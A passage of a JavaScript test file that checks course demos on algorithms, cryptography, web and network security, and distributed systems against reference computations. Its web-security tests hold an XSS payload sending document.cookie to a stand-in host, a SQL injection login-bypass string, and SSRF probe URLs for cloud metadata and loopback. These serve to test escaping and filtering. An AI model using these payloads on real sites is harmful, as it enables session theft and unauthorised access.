  { const brute = s => [...s].map((_, q) => { const w = s.slice(0, q + 1); for (let k = q; k > 0; k--) if (w.slice(0, k) === w.slice(q + 1 - k)) return k; return 0; }); eq('prefix function by brute-force border search', [sm.pi, sm.pi2], [brute(P), brute('aabaab')]); }
  eq('pattern hash = 121312 mod 11', sm.hp, 121312 % 11);
  { const want = []; for (let i = 0; i + 6 <= T.length; i++) { const w = T.substr(i, 6); if (w !== P && +[...w].map(Q.code).join('') % 11 === 121312 % 11) want.push(i); } eq('spurious hits = windows with equal number mod 11 but different text', sm.rk[1], want); }
  eq('KMP uses fewer comparisons than naive here', sm.kmpCmp < sm.naive[1], true);
  const nt = G('number-theory-algorithms');
  { let g = 1; for (let d = 1; d <= 1386; d++) if (3780 % d === 0 && 1386 % d === 0) g = d; eq('gcd by checking every divisor', nt.gcd, g); }
  eq('Bézout coefficients satisfy 3780x + 1386y = gcd', 3780 * nt.bez[0] + 1386 * nt.bez[1], nt.gcd);
  { let x = 0; while ((17 * x) % 120 !== 1) x++; eq('inverse of 17 mod 120 by search', nt.inv, x); }
  eq('5^117 mod 23 by BigInt', nt.pow, Number(5n ** 117n % 23n));
  { const pr = []; for (let n = 2; n <= 50; n++) { let ok = true; for (let d = 2; d < n; d++) if (n % d === 0) ok = false; if (ok) pr.push(n); } eq('15 primes ≤ 50 by trial division', nt.primes, pr.length); }
  eq('561 = 3·11·17 is composite, Fermat base 2 is fooled, Miller–Rabin rejects', [561 % 3, nt.fermat561, nt.mr561], [0, Number(2n ** 560n % 561n), false]);
  { let x = 0; while (!(x % 4 === 1 && x % 5 === 2 && x % 7 === 3)) x++; eq('CRT solution by search', nt.crt, x); }
  eq('3780 = product of its factors; 3^100 mod 7', [nt.f3780.reduce((a, b) => a * b, 1), nt.t3], [3780, Number(3n ** 100n % 7n)]);
  const fw = G('fenwick-sparse-tables'), A = Q.DATA;
  { const pre = i => A.slice(0, i).reduce((s, v) => s + v, 0); eq('prefix(6), prefix(7), sum(3..6) by direct loops', [fw.p6, fw.p7, fw.range], [pre(6), pre(7), pre(6) - pre(2)]); const B = A.slice(); B[2] += 4; eq('after add(3, +4) by direct loop', fw.after, B.slice(2, 6).reduce((s, v) => s + v, 0)); }
  eq('each tree[i] = sum of its covered range', fw.tree.every((v, k) => { const i = k + 1, l = i - (i & -i); return v === A.slice(l, i).reduce((s, x) => s + x, 0); }), true);
  { let inv = 0; for (let i = 0; i < A.length; i++) for (let j = i + 1; j < A.length; j++) if (A[i] > A[j]) inv++; eq('inversions by O(n²) pairs', fw.inv, inv); }
  eq('sparse-table RMQ = Math.min over a[2..7], every table entry = direct min', [fw.rmq, fw.st.every((row, k) => row.every((v, i) => v === Math.min(...A.slice(i, i + (1 << k)))))], [Math.min(...A.slice(2, 8)), true]);
  const cg = G('computational-geometry');
  eq('orientation signs', cg.o.map(Math.sign), [1, -1]);
  { const lineX = (p, q, y) => p[0] + (y - p[1]) * (q[0] - p[0]) / (q[1] - p[1]); const s1 = (() => { const [p1, p2, p3, p4] = [[1, 1], [7, 5], [1, 6], [6, 0]]; const d = (p2[0] - p1[0]) * (p4[1] - p3[1]) - (p2[1] - p1[1]) * (p4[0] - p3[0]); const t = ((p3[0] - p1[0]) * (p4[1] - p3[1]) - (p3[1] - p1[1]) * (p4[0] - p3[0])) / d, u = ((p3[0] - p1[0]) * (p2[1] - p1[1]) - (p3[1] - p1[1]) * (p2[0] - p1[0])) / d; return t >= 0 && t <= 1 && u >= 0 && u <= 1; })(); const s2 = (() => { const [p1, p2, p3, p4] = [[1, 1], [4, 3], [5, 0], [8, 6]]; const d = (p2[0] - p1[0]) * (p4[1] - p3[1]) - (p2[1] - p1[1]) * (p4[0] - p3[0]); const t = ((p3[0] - p1[0]) * (p4[1] - p3[1]) - (p3[1] - p1[1]) * (p4[0] - p3[0])) / d, u = ((p3[0] - p1[0]) * (p2[1] - p1[1]) - (p3[1] - p1[1]) * (p2[0] - p1[0])) / d; return t >= 0 && t <= 1 && u >= 0 && u <= 1; })(); eq('segment answers by parametric solve', cg.seg, [s1, s2]); void lineX; }
  { /* area by fan triangulation from vertex 0 with |cross|/2, valid here because the polygon is star-shaped from (1,1)? use a fine grid count instead */ let c = 0; const N = 200; for (let i = 0; i < 9 * N; i++) for (let j = 0; j < 9 * N; j++) if (Q.inPoly([(i + 0.5) / N, (j + 0.5) / N], Q.POLY).inside) c++; close('shoelace area ≈ grid cell count', cg.area, c / (N * N), 0.05); }
  eq('ray casting verdicts for (4,5), (4,3), (6,5.5)', cg.inside, [true, true, false]);
  { const H = cg.hull, n = H.length, P2 = Q.PTS; const allLeft = P2.every(p => H.every((a, k) => Q.cross(a, H[(k + 1) % n], p) >= 0)); const strictTurns = H.every((a, k) => Q.cross(a, H[(k + 1) % n], H[(k + 2) % n]) > 0); const extreme = P2.filter(p => !P2.some((q, i) => P2.some((r, j) => P2.some((s, k) => i < j && j < k && [q, r, s].every(z => z !== p) && Q.cross(q, r, s) !== 0 && Math.sign(Q.cross(q, r, p)) * Math.sign(Q.cross(q, r, s)) >= 0 && Math.sign(Q.cross(r, s, p)) * Math.sign(Q.cross(r, s, q)) >= 0 && Math.sign(Q.cross(s, q, p)) * Math.sign(Q.cross(s, q, r)) >= 0)))); eq('hull: every point on the left of every edge, strict left turns, vertices = points in no triangle of others', [allLeft, strictTurns, H.map(String).sort(), n], [true, true, extreme.map(String).sort(), 7]); }
  close('hull area by shoelace = 56.5', cg.hullArea, 56.5, 1e-9);
}

// --- Security I: hashes, HMAC, PBKDF2 and TOTP against Node's crypto module and RFC 6238/7636 vectors; toy cipher modes against brute-force inversion; RSA and DH against BigInt arithmetic; certificate dates by calendar arithmetic ---
{
  const G = id => VCS.content[id].G().verify, Q = VCS.sec, C = require('crypto'), u = Q.utf8;
  const sh = s => C.createHash('sha256').update(s).digest('hex'), hm = (k, m) => C.createHmac('sha256', k).update(m).digest('hex');
  eq('SHA-256 / SHA-1 match Node crypto on short and multi-block inputs', [Q.hex(Q.sha256(u('abc'))), Q.hex(Q.sha256(u('y'.repeat(130)))), Q.hex(Q.sha1(u('abc')))], [sh('abc'), sh('y'.repeat(130)), C.createHash('sha1').update('abc').digest('hex')]);
  eq('HMAC-SHA-256 and PBKDF2 match Node crypto', [Q.hex(Q.hmac(Q.sha256, u('k'.repeat(70)), u('msg'))), Q.hex(Q.pbkdf2(u('pw'), u('salt'), 50, 40))], [hm('k'.repeat(70), 'msg'), C.pbkdf2Sync('pw', 'salt', 50, 40, 'sha256').toString('hex')]);
  eq('TOTP (SHA-1, 8 digits) reproduces RFC 6238 test vectors', [59, 1111111109, 1234567890, 2000000000].map(t => Q.totp(u('12345678901234567890'), t, 8).code), ['94287082', '07081804', '89005924', '69279037']);
  eq('PKCE S256 reproduces the RFC 7636 example', Q.b64url(Q.sha256(u('dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk'))), 'E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM');
  const se = G('symmetric-encryption');
  { let ok = true; for (let b = 0; b < 65536; b++) if (Q.dec16(Q.enc16(b, 0x5a), 0x5a) !== b) { ok = false; break; } eq('toy Feistel is a permutation (decrypt ∘ encrypt = id on all 2¹⁶ blocks)', ok, true); }
  eq('ECB keeps 2 plaintext values → few ciphertext values; CBC and CTR round-trip; nonce reuse leaks p ⊕ p′; tamper detected', [se.ecb <= 8, se.cbcBack, se.ctrBack, se.leak, se.tamper], [true, true, true, true, true]);
  eq('encrypt-then-MAC tag = Node HMAC over nonce ‖ ciphertext', se.tag, C.createHmac('sha256', 'mac-key').update(Buffer.from([0x2b].concat(Q.ctr(Q.PIC.px, 0x5a, 0x2b)))).digest('hex'));
  eq('PKCS#7 of HELLO to 8 bytes', se.pad, [72, 69, 76, 76, 79, 3, 3, 3]);
  const pk = G('public-key-cryptography'), n = 2773n, bp = (b, e, m) => { let r = 1n; b = BigInt(b) % m; for (let i = 0n; i < BigInt(e); i++) r = r * b % m; return Number(r); };
  eq('RSA: e·d ≡ 1 mod φ; encryption/decryption/malleability by naive repeated multiplication', [17 * pk.d % 2668, bp(920, 17, n), bp(pk.c, pk.d, n), bp(pk.c * bp(2, 17, n), pk.d, n)], [1, pk.c, 920, 1840]);
  eq('signature verifies for 1234 only', [bp(pk.sig, 17, n), pk.ok, pk.bad], [1234, true, false]);
  { const [g, A, B, kA, kB] = pk.dh, p = 467n; let ord = 1, x = g; while (x !== 1) { x = x * g % 467; ord++; } eq('DH: g generates all 466 units; shared keys agree by naive powering', [ord, bp(g, 153, p), bp(g, 197, p), bp(B, 153, p), bp(A, 197, p)], [466, A, B, kA, kA]); eq('DH keys equal', kA, kB); }
  const hp = G('hashing-macs-passwords');
  eq('avalanche count by Node digests', hp.aval, (() => { const a = C.createHash('sha256').update('transfer 100').digest(), b = C.createHash('sha256').update('transfer 900').digest(); let c = 0; for (let i = 0; i < 32; i++) { let v = a[i] ^ b[i]; while (v) { c += v & 1; v >>= 1; } } return c; })());
  { const [j, i] = hp.bday, pre = s => C.createHash('sha256').update(s).digest().readUInt16BE(0); const seen = new Set(); let first = -1; for (let k = 0; k < i; k++) seen.add(pre('msg-' + k)); first = seen.has(pre('msg-' + i)); eq('birthday pair collides on 16 bits and is the first repeat', [pre('msg-' + j) === pre('msg-' + i), first, new Set(Array.from({ length: i }, (_, k) => pre('msg-' + k))).size], [true, true, i]); }
  eq('HMAC tags and PBKDF2 salted hashes by Node crypto', [hp.t1, hp.t2, hp.pA, hp.pB], [hm('server-key', 'user=42&role=viewer'), hm('server-key', 'user=42&role=admin'), C.pbkdf2Sync('correct horse', 'salt-A1', 1000, 16, 'sha256').toString('hex'), C.pbkdf2Sync('correct horse', 'salt-B7', 1000, 16, 'sha256').toString('hex')]);
  { let p = 1; for (let i = 0; i < 23; i++) p *= (365 - i) / 365; close('P(shared birthday, 23) by product', hp.p23, 1 - p, 1e-4); eq('26⁸ keyspace', hp.ks, 208827064576); }
  const tl = G('tls-certificates');
  eq('chain valid on 2026-12-29; failure reasons for host, date, tamper, trust', [tl.ok, tl.why], [true, ['name mismatch', 'outside validity period', 'bad signature', 'untrusted root']]);
  eq('leaf lifetime 2026-10-01 → 2027-04-19 = 200 days (31+30+31+31+28+31+18)', tl.days, 31 + 30 + 31 + 31 + 28 + 31 + 18);
}

// --- Security II: injection rows by hand, escaping and HMAC CSRF tokens via Node crypto, SSRF and firewall CIDR matches via net.BlockList and WHATWG URL parsing, JWT/HOTP/TOTP via Node crypto, passkey RSA by naive powering, SYN backlog by closed form ---
{
  const G = id => VCS.content[id].G().verify, B = VCS.secb, C = require('crypto'), net = require('net');
  const w = G('web-application-security');
  eq('SQL: injected OR matches all 3 users, parameters match none, admin\' -- logs in as admin, honest login only river', [w.all, w.first, w.par, w.comment, w.honest], [3, 'admin', 0, ['admin'], ['river']]);
  eq('concatenated SQL text is exactly the string with the comment swallowing the password check', B.loginConcat("' OR '1'='1' --", 'anything').sql, "SELECT * FROM users WHERE name = '' OR '1'='1' --' AND pw_hash = '" + C.createHash('sha256').update('anything').digest('hex').slice(0, 12) + "'");
  { const raw = 'nice post<img src=x onerror="fetch(\'//evil.example/?c=\'+document.cookie)">', esc = raw.split('&').join('&amp;').split('<').join('&lt;').split('>').join('&gt;').split('"').join('&quot;').split("'").join('&#39;'); eq('HTML escaping matches a split/join implementation; encoded output has no tag', [w.enc, w.xss, /</.test(w.enc)], [esc, [true, false], false]); }
  eq('SameSite cross-site POST / top-level GET per RFC 6265bis', w.ss, [['Strict', false, false], ['Lax', false, true], ['None', true, true]]);
  eq('CSRF token = Node HMAC-SHA-256', w.tok, C.createHmac('sha256', 'csrf-server-key').update('sid-7f3a').digest('hex').slice(0, 32));
  { const bl = new net.BlockList(); [['0.0.0.0', 8], ['10.0.0.0', 8], ['127.0.0.0', 8], ['169.254.0.0', 16], ['172.16.0.0', 12], ['192.168.0.0', 16]].forEach(([a, l]) => bl.addSubnet(a, l)); const host = u => new URL(u).hostname; const res = ['https://images.example/cat.png', 'http://169.254.169.254/latest/meta-data/', 'http://2130706433/admin', 'http://sneaky.example/'].map(u => { const h = host(u), ip = B.DNS[h] || h; return !bl.check(ip); }); eq('SSRF verdicts by net.BlockList with WHATWG URL normalising 2130706433 → 127.0.0.1', [w.ssrf, host('http://2130706433/'), w.ips[2]], [res, '127.0.0.1', '127.0.0.1']); eq('172.31.4.2 inside, 172.32.0.1 outside 172.16/12', [bl.check('172.31.4.2'), bl.check('172.32.0.1'), B.ssrfCheck('http://172.31.4.2/').ok, B.ssrfCheck('http://172.32.0.1/').ok], [true, false, false, true]); }
  const a = G('authentication-oauth');
  { const [h, p, s] = a.tok.split('.'); eq('JWT signature = Node HMAC base64url; payload decodes with Buffer', [s, JSON.parse(Buffer.from(p, 'base64url').toString()).role, JSON.parse(Buffer.from(h, 'base64url').toString()).alg], [C.createHmac('sha256', B.JWT_KEY).update(h + '.' + p).digest('base64url'), 'viewer', 'HS256']); }
  eq('JWT verdicts: valid, edited, alg none, expired', a.v, ['valid', 'bad signature', 'alg “none” not allowed', 'expired']);
  { const hotp = (key, T, d) => { const b = Buffer.alloc(8); b.writeBigUInt64BE(BigInt(T)); const hm = C.createHmac('sha1', key).update(b).digest(), o = hm[19] & 15; return String((hm.readUInt32BE(o) & 0x7fffffff) % 10 ** d).padStart(d, '0'); };
    eq('TOTP via Node HOTP: RFC vector t = 59 and demo steps', [a.rfc, a.c0, a.late, a.accepted], [hotp('12345678901234567890', 1, 8), [Math.floor(1798500017 / 30), hotp('demo-totp-secret!!!!', Math.floor(1798500017 / 30), 6)], [Math.floor(1798500062 / 30), hotp('demo-totp-secret!!!!', Math.floor(1798500062 / 30), 6)], false]); }
  eq('PKCE challenge (RFC 7636) and exchange outcomes', [a.ch, a.ex], [C.createHash('sha256').update('dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk').digest('base64url'), [true, false]]);
  { const data = JSON.stringify({ type: 'webauthn.get', challenge: 'c-91f2', origin: 'https://shop.example' }), d = C.createHash('sha256').update(data).digest(), h = ((d[0] << 16) | (d[1] << 8) | d[2]) % 3233; let s = 1; for (let i = 0; i < 2753; i++) s = s * h % 3233; let back = 1; for (let i = 0; i < 17; i++) back = back * s % 3233;
    eq('passkey: digest, RSA signature by naive powering (n = 3233, d = 2753), verifies; origin and replay rejected', [a.sig, back === h, 17 * 2753 % 3120, a.pk], [[h, s], true, 1, [true, false, false]]); }
  const n = G('network-security');
  { const m = (c, ip) => { const [b, l] = c.split('/'), bl = new net.BlockList(); bl.addSubnet(b, +l); return bl.check(ip); }; const first = p => { const i = B.RULES.findIndex(r => (r.proto === p.proto) && m(r.src, p.src) && m(r.dst, p.dst) && r.dport === p.dport); return [i, i < 0 ? 'deny' : B.RULES[i].action]; };
    eq('first-match ACL by net.BlockList', n.acl, B.PACKETS.map(first)); eq('ACL outcomes and shadowed admin SSH', [n.acl.map(x => x[1]), n.sw], [['allow', 'allow', 'deny', 'deny', 'allow'], [0, 'deny']]); }
  eq('stateful: reply allowed, unsolicited and wrong-port denied', n.st, ['allow', 'allow', 'deny', 'deny']);
  { let alert = null; const ev = B.SCAN; for (const e of ev) { const ports = new Set(ev.filter(x => x.src === e.src && x.t <= e.t && x.t > e.t - 10).map(x => x.dport)); if (ports.size >= 5) { alert = [e.src, e.t, ports.size]; break; } } eq('scan detector first alert by brute force; only one source alerts', [n.scan[0], n.scan.length], [alert, 1]); }
  eq('SYN backlog: ⌈128/20⌉ = 7 s, refused 40 − 6 = 34 s, cookies 0, 4/s never fills, ⌈256/10⌉ = 26', [n.full, n.dropped, n.ck, n.lo, B.synFlood(256, 10, 30, 40).full], [Math.ceil(128 / 20), 40 - (Math.ceil(128 / 20) - 1), 0, null, Math.ceil(256 / 10)]);
  eq('WireGuard overhead 20+8+16+16 and 40+8+16+16; 1500 − 80 = 1420', [n.wg, 1500 - n.wg[1]], [[60, 80], 1420]);
}

// --- System design I: LRU via Map order, FIFO via queue, optimal hits by exhaustive memoised search, hash ring via Node crypto + linear scan, balancer re-simulation, limiter and queue numbers by hand, message totals by arithmetic ---
{
  const G = id => VCS.content[id].G().verify, D = VCS.sd, C = require('crypto');
  const tr = D.TRACE;
  { const lru = cap => { const m = new Map(); let h = 0; for (const k of tr) { if (m.has(k)) { h++; m.delete(k); } else if (m.size >= cap) m.delete(m.keys().next().value); m.set(k, 1); } return h; };
    const fifo = cap => { const q = []; let h = 0; for (const k of tr) { if (q.includes(k)) h++; else { if (q.length >= cap) q.shift(); q.push(k); } } return h; };
    const lfu = cap => { const c = [], f = {}, last = {}; let h = 0; tr.forEach((k, i) => { f[k] = (f[k] || 0) + 1; if (c.includes(k)) h++; else { if (c.length >= cap) { let v = c[0]; for (const x of c) if (f[x] < f[v] || (f[x] === f[v] && last[x] < last[v])) v = x; c.splice(c.indexOf(v), 1); } c.push(k); } last[k] = i; }); return h; };
    const best = cap => { const memo = new Map(); const go = (i, set) => { if (i === tr.length) return 0; const key = i + '|' + [...set].sort().join(''); if (memo.has(key)) return memo.get(key); const k = tr[i]; let r; if (set.has(k)) r = 1 + go(i + 1, set); else if (set.size < cap) r = go(i + 1, new Set([...set, k])); else { r = 0; for (const v of set) { const s2 = new Set(set); s2.delete(v); s2.add(k); r = Math.max(r, go(i + 1, s2)); } } memo.set(key, r); return r; }; return go(0, new Set()); };
    const c = G('caching-strategies');
    eq('cache hits: FIFO queue, LRU Map, LFU scan, OPT = exhaustive maximum over all eviction choices', c.hits, [['FIFO', fifo(3)], ['LRU', lru(3)], ['LFU', lfu(3)], ['OPT', best(3)]]);
    eq('Belady equals the exhaustive optimum for capacities 2–5', [2, 3, 4, 5].map(k => D.cacheSim(tr, k, 'OPT').hits), [2, 3, 4, 5].map(best));
    eq('latency h·1 + (1−h)·50 and TTL peaks', [c.l90, c.l99, c.peak[0]], [5.9, 1.49, 1000]);
    const tt = D.ttlExpiry(), ks = Object.keys(tt.jit).map(Number); eq('jittered expiries: 1000 keys inside [270, 330), peak = max bucket', [Object.values(tt.jit).reduce((a, b) => a + b, 0), Math.min(...ks) >= 270, Math.max(...ks) < 330, c.peak[1]], [1000, true, true, Math.max(...Object.values(tt.jit))]); }
  { const h = s => C.createHash('sha256').update(s).digest().readUInt32BE(0), place = (nodes, v) => { const pts = []; nodes.forEach(n => { for (let i = 0; i < v; i++) pts.push([h(n + '#' + i), n]); }); return D.KEYS.map(k => { const x = h(k); let bestP = null, minP = null; for (const p of pts) { if (p[0] >= x && (!bestP || p[0] < bestP[0])) bestP = p; if (!minP || p[0] < minP[0]) minP = p; } return (bestP || minP)[1]; }); };
    const four = ['node-A', 'node-B', 'node-C', 'node-D'], a = place(four, 100), b = place(four.concat(['node-E']), 100), cnt = w => four.map(n => w.filter(x => x === n).length), one = cnt(place(four, 1));
    const l = G('load-balancing-consistent-hashing'), m4 = D.KEYS.map(k => four[h(k) % 4]), m5 = D.KEYS.map(k => four.concat(['node-E'])[h(k) % 5]);
    eq('ring placement via Node SHA-256 and linear successor scan: counts, 1-vnode spread, moved keys, mod-N moves', [Object.values(l.counts4), l.one, l.hundred, l.moved], [cnt(a), [Math.min(...one), Math.max(...one)], [Math.min(...cnt(a)), Math.max(...cnt(a))], [a.filter((n, i) => n !== b[i]).length, m4.filter((n, i) => n !== m5[i]).length, b.filter(n => n === 'node-E').length]]);
    eq('every moved key goes to the new node', a.every((n, i) => n === b[i] || b[i] === 'node-E'), true);
    const r = D.rng(11), dur = Array.from({ length: 400 }, () => r() < 0.1 ? 40 + Math.floor(r() * 40) : 1 + Math.floor(r() * 6));
    const sim = pick => { const ends = [[], [], [], []]; let peak = 0, rr = 0; for (let t = 0; t < 400; t++) { for (const e of ends) for (let j = e.length - 1; j >= 0; j--) if (e[j] <= t) e.splice(j, 1); const s = pick(ends.map(e => e.length), rr++); ends[s].push(t + dur[t]); peak = Math.max(peak, ...ends.map(e => e.length)); } return peak; };
    eq('balancer peaks re-simulated (RR, least-connections); P2C between; assignments sum to 400', [l.peaks[0], l.peaks[1], l.peaks[1] <= l.peaks[2] && l.peaks[2] <= l.peaks[0], l.assigned.map(x => x.reduce((p, q) => p + q, 0))], [sim((ld, k) => k % 4), sim(ld => ld.indexOf(Math.min(...ld))), true, [400, 400, 400]]); }
  { const rl = G('rate-limiting-backpressure');
    eq('boundary burst: fixed window 10 + 10, sliding log 10, sliding counter 10 + 1, token bucket 10 + ⌊0.9 + 0.1⌋', [rl.allowed, rl.fwMax, rl.est], [[20, 10, 11, 11], 20, [+(10 * 0.99).toFixed(3), +(10 * 0.98 + 1).toFixed(3)]]);
    eq('accept patterns: token bucket takes the refilled token at exactly 1.00 s; sliding counter rejects 1.00 (est 10) and accepts 1.01 (est 9.9)', [D.tokenBucket(D.BURST, 10, 10).map(r => r.ok ? 1 : 0).join(''), D.slidingCounter(D.BURST, 10, 1).map(r => r.ok ? 1 : 0).join('')], ['1'.repeat(11) + '0'.repeat(9), '1'.repeat(10) + '01' + '0'.repeat(8)]);
    eq('bounded queue: full after 200 / (120 − 100) s, shed 20 · (30 − 10), wait 200 / 100', [rl.full, rl.dropped, rl.wait], [200 / 20, 20 * 20, 2]); }
  { const q = G('message-queues-delivery'), sum = D.MSGS.reduce((s, m) => s + m.amt, 0), m3 = D.MSGS.find(m => m.id === 'm3').amt;
    eq('message totals: correct − m3, correct + m3, correct; DLQ holds the poison message', [q.totals, q.expected, q.dlq], [[sum - m3, sum + m3, sum], 100, [['m5'], ['m5'], []]]);
    eq('max receive 1 sends m5 to DLQ after one attempt; 5 after five', [D.mq('atLeast', true, 1).log.filter(x => x[0] === 'm5' && /throws/.test(x[1])).length, D.mq('atLeast', true, 5).log.filter(x => x[0] === 'm5' && /throws/.test(x[1])).length], [1, 5]); }
}

// --- System design II: retries and pagination re-simulated, ETags via Node crypto, read routing by hand, shard hashes via Node crypto, minimal partition moves, Raft scenario on every slider seed plus randomised safety invariants (election safety, log matching, leader completeness, state-machine safety, current-term commit rule) ---
{
  const G = id => VCS.content[id].G().verify, B = VCS.sdb, C = require('crypto');
  const a = G('api-design');
  eq('retries: no key → one charge per attempt, key → one charge; totals ×25', [a.charges, a.totals, [0, 1, 4].map(l => [B.retryPost(l, false).charges, B.retryPost(l, true).charges])], [[3, 1], [75, 25], [[1, 1], [2, 1], [5, 1]]]);
  { let list = Array.from({ length: 20 }, (_, i) => 20 - i); const ops = [l => [22, 21, ...l], l => l.filter(x => x !== 15)], off = [], cur = []; let last = Infinity, l2 = list.slice();
    for (let p = 0; p < 3; p++) { off.push(list.slice(5 * p, 5 * p + 5)); const pg = l2.filter(x => x < last).slice(0, 5); cur.push(pg); last = pg[4]; if (ops[p]) { list = ops[p](list); l2 = ops[p](l2); } }
    const flat = off.flat(), d = flat.filter((x, i) => flat.indexOf(x) !== i), miss = list.filter(x => x <= 20 && x >= Math.min(...flat) && !flat.includes(x));
    eq('offset pages re-simulated: duplicates 17, 16, missed 12; keyset pages clean', [a.off, a.cur], [[off, d, miss], [cur, [], []]]); eq('offset duplicates and gap', [d, miss], [[17, 16], [12]]); }
  { const et = o => '"' + C.createHash('sha256').update(JSON.stringify(o)).digest('hex').slice(0, 16) + '"';
    eq('ETags = first 16 hex of SHA-256 of the JSON body; stale If-Match → 412; finals', [a.etags, a.codes, a.lost, a.final], [[et({ title: 'Draft', status: 'open' }), et({ title: 'Final', status: 'open' })], ['200', '200', '200', '412 Precondition Failed', '200', '200'], [true, false], [{ title: 'Draft', status: 'closed' }, { title: 'Final', status: 'closed' }]]); }
  eq('conditional GET bytes: 100 × 48000 vs 4 × 48000 + 96 × 200', a.cg, [4800000, 211200]);
  eq('RFC 9110 method table: safe {GET, HEAD, OPTIONS}, idempotent adds PUT, DELETE', B.METHODS.map(m => m.join(':')), ['GET:true:true', 'HEAD:true:true', 'OPTIONS:true:true', 'PUT:false:true', 'DELETE:false:true', 'POST:false:false', 'PATCH:false:false']);
  const r = G('replication-sharding');
  { const lag = { L: 0, F1: 50, F2: 400 }, run = route => { let prev = 0, ryw = 0, mono = 0; [[100, 'F1'], [200, 'F2'], [600, 'F2']].forEach(([t, rep]) => { const x = route(t, rep), v = t >= lag[x] ? 2 : 1; if (v === 1) ryw++; if (v < prev) mono++; prev = Math.max(prev, v); }); return [ryw, mono]; };
    eq('read routing by hand: any → 1 RYW + 1 monotonic; sticky, leader, LSN → 0', [r.any, r.fixes], [run((t, x) => x), [run(() => 'F1'), run(() => 'L'), run((t, x) => t >= lag[x] ? x : 'L')].map(v => v[0] + v[1])]); }
  eq('commit latency max(local, RTT): async 1, semi 2, sync 70; risk 2000 × 0.4', [r.lat, B.atRisk(2000, 400)], [[1, 2, 70], 800]);
  { const h = s => C.createHash('sha256').update(s).digest().readUInt32BE(0), ids = Array.from({ length: 1000 }, (_, i) => 990001 + i), cnt = f => { const c = [0, 0, 0, 0]; ids.forEach(i => c[f(i)]++); return c; };
    const rng = []; for (let i = 600000; i <= 600100; i++) rng.push(h('order-' + i) % 4);
    eq('shard loads via Node SHA-256 and range bounds; range query fan-out', [r.range, r.hash, r.rq], [cnt(i => i > 750000 ? 3 : i > 500000 ? 2 : i > 250000 ? 1 : 0), cnt(i => h('order-' + i) % 4), [1, new Set(rng).size]]);
    const K = Array.from({ length: 1000 }, (_, i) => 'key-' + i);
    eq('resharding via Node SHA-256: mod 4→5, mod 4→8, keys in moved partitions', r.moves, [K.filter(k => h(k) % 4 !== h(k) % 5).length, K.filter(k => h(k) % 4 !== h(k) % 8).length, K.filter(k => r.parts.includes(h(k) % 16)).length]);
    eq('partition rebalance is minimal (⌊16/5⌋ = 3 moves) and balanced', [r.parts.length, Math.max(...r.load) - Math.min(...r.load) <= 1, r.load.reduce((x, y) => x + y, 0)], [3, true, 16]); }
  const f = G('raft-consensus');
  eq('Raft seed 1: leaders, final log, x=9 never committed, 2 truncations, majority 3', [f.leaders.map(x => x[1]), f.fin, f.same, f.x9, f.trunc, f.maj], [['S2:1', 'S3:2', 'S1:3'], ['no-op', 'x=1', 'y=2', 'x=3', 'no-op', 'y=7', 'no-op', 'y=4'], true, false, 2, 3]);
  eq('identical timeouts → split votes: 6 terms, no leader in 1 s; random → term 1 leader', f.split, [6, 0, 1]);
  { const ok = []; for (let s = 1; s <= 9; s++) { const x = B.raft({ seed: s, script: B.SCRIPT }), N = x.nodes, heal = x.ev.find(e => e.kind === 'heal').snap; ok.push([N.every(n => JSON.stringify(n.log) === JSON.stringify(N[0].log)), x.commits.some(c => c[4] === 'x=9'), x.commits.some(c => c[4] === 'y=4'), heal.filter(n => n.log.some(e => e.cmd === 'x=9')).length]); }
    eq('every slider seed 1–9: logs identical, x=9 uncommitted, y=4 committed, x=9 held by exactly 2 before healing', ok, Array(9).fill([true, false, true, 2])); }
  { let bad = 0, runs = 0, commitsSeen = 0, leaderCommits = 0;
    for (let seed = 1; seed <= 60; seed++) {
      const R = VCS.sd.rng(seed * 7 + 3), sc = []; let k = 0;
      for (let t = 100; t < 2600; t += 50 + Math.floor(R() * 150)) { const x = R(); if (x < 0.5) sc.push([t, 'client', 'c' + (k++)]); else if (x < 0.62) sc.push([t, 'crash', Math.floor(R() * 5)]); else if (x < 0.74) sc.push([t, 'restart']); else if (x < 0.86) sc.push([t, 'partition', [0, 1, 2, 3, 4].filter(() => R() < 0.4)]); else sc.push([t, 'heal']); }
      sc.push([2700, 'heal']); [0, 1, 2, 3, 4].forEach(i => sc.push([2700, 'restart', i]));
      const x = B.raft({ seed, script: sc, until: 4000, delay: [5, 30], drop: 0.08 }); runs++;
      for (const t in x.leaders) if (x.leaders[t].length > 1) bad++;
      const at = {}; x.commits.forEach(([, , i, term, cmd]) => { const v = term + ':' + cmd; if (at[i] !== undefined && at[i] !== v) bad++; at[i] = v; }); commitsSeen += Object.keys(at).length;
      x.ev.filter(e => e.kind === 'leader').forEach(e => { const id = +e.text.match(/^S(\d)/)[1] - 1, L = e.snap[id]; x.commits.filter(c => c[0] < e.t).forEach(([, , i, term, cmd]) => { const y = L.log[i - 1]; if (!y || y.term !== term || y.cmd !== cmd) bad++; }); });
      x.ev.filter(e => e.kind === 'commit').forEach(e => { const id = +e.text.match(/^S(\d)/)[1] - 1, L = e.snap[id], n = +e.text.match(/index (\d+)/)[1]; leaderCommits++; if (L.log[n - 1].term !== L.term) bad++; });
      const N = x.nodes; for (let p = 0; p < 5; p++) for (let q = p + 1; q < 5; q++) { const A = N[p].log, Bq = N[q].log; for (let i = Math.min(A.length, Bq.length) - 1; i >= 1; i--) if (A[i].term === Bq[i].term) { for (let j = 1; j <= i; j++) if (A[j].term !== Bq[j].term || A[j].cmd !== Bq[j].cmd) bad++; break; } }
      if (!N.every(n => JSON.stringify(n.log) === JSON.stringify(N[0].log))) bad++;
    }
    eq('60 randomised Raft runs (8 % loss, 5–30 ms reordering delays, crashes, partitions): 0 safety violations, all converge', [bad, runs, commitsSeen > 500, leaderCommits > 500], [0, 60, true, true]); }
  { const cf = B.commitIndexFor;
    eq('commit rule on the older-term trap: leader in term 4 holds [t1, t2] with index 2 on 3 of 5 → stays 1; after a term-4 entry reaches 3 of 5 → 3', [cf([0, 1, 2], [2, 2, 2, 1, 1], 4, 1, 3), cf([0, 1, 2, 4], [3, 3, 3, 1, 1], 4, 1, 3), cf([0, 1, 2, 4], [3, 3, 2, 1, 1], 4, 1, 3), cf([0, 4, 4], [2, 1, 1, 0, 0], 4, 0, 3)], [1, 3, 1, 1]); }
